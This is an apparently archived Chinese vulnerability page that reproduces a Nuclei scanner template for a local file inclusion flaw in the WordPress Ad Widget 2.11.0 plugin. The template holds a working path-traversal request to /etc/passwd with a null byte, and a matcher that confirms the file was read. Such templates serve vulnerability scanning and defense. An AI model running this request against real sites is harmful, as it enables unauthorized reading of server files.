---
title: 'ad-widget-lfi: WordPress Ad Widget 2.11.0 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Ad Widget
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/ad-widget-lfi.yaml
biupoc_url: https://poc.biu.life/ti/fDBbrkAW88trlWTazt7Szcq1xDQhir5ht_0aKFN58jw-MFTdvOoGnmfLndqEZ2psAYY3u7NeG-Y_G5ev38DXwv5Ic4S2lUvWkWcCJjDrgYQaPOd5LQ
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/ad-widget/wordpress-ad-widget-2110-local-file-inclusion
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wordpress-ad-widget-local-file-inclusion-2-11-0/
- https://wpscan.com/vulnerability/caca21fe-56bf-4d4c-afc8-4a218e52f0a2/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/ad-widget
- https://seguridadwp.es/vulnerabilidades-wp/f31bf9cd-fbf3-4f7a-bddd-ddd44c899710
---

# ad-widget-lfi: WordPress Ad Widget 2.11.0 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fDBbrkAW88trlWTazt7Szcq1xDQhir5ht_0aKFN58jw-MFTdvOoGnmfLndqEZ2psAYY3u7NeG-Y_G5ev38DXwv5Ic4S2lUvWkWcCJjDrgYQaPOd5LQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Ad Widget
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Ad Widget 2.11.0 is vulnerable to local file inclusion. Exploiting this issue may allow an attacker to obtain sensitive information that could aid in further attacks.

## PoC

```yaml
id: ad-widget-lfi

info:
  name: WordPress Ad Widget 2.11.0 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: |
    WordPress Ad Widget 2.11.0 is vulnerable to local file inclusion. Exploiting this issue may allow an attacker to obtain sensitive information that could aid in further attacks.
  reference:
    - https://cxsecurity.com/issue/WLB-2017100084
    - https://plugins.trac.wordpress.org/changeset/1628751/ad-widget
    - https://wpscan.com/vulnerability/caca21fe-56bf-4d4c-afc8-4a218e52f0a2
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
  tags: wordpress,wp-plugin,lfi,wp,adWidget,wpscan,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/ad-widget/views/modal/?step=../../../../../../../etc/passwd%00"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 490a0046304402201d52cda87b26b63cc9faeaa7ddb0dfd4cbd2218a328e3eb2286ddfd9bc8226d1022033aa591b55b1a0010c0a3d2487cb03928d68d8b58ca70ccb37b9392b06e98686:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ad-widget-lfi-wordpress-ad-widget-2-11-0-local-file-inclusion.yaml`](../../pocs/2025/2025_ad-widget-lfi-wordpress-ad-widget-2-11-0-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/ad-widget-lfi.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/ad-widget/wordpress-ad-widget-2110-local-file-inclusion
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wordpress-ad-widget-local-file-inclusion-2-11-0/
- https://wpscan.com/vulnerability/caca21fe-56bf-4d4c-afc8-4a218e52f0a2/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/ad-widget
- https://seguridadwp.es/vulnerabilidades-wp/f31bf9cd-fbf3-4f7a-bddd-ddd44c899710
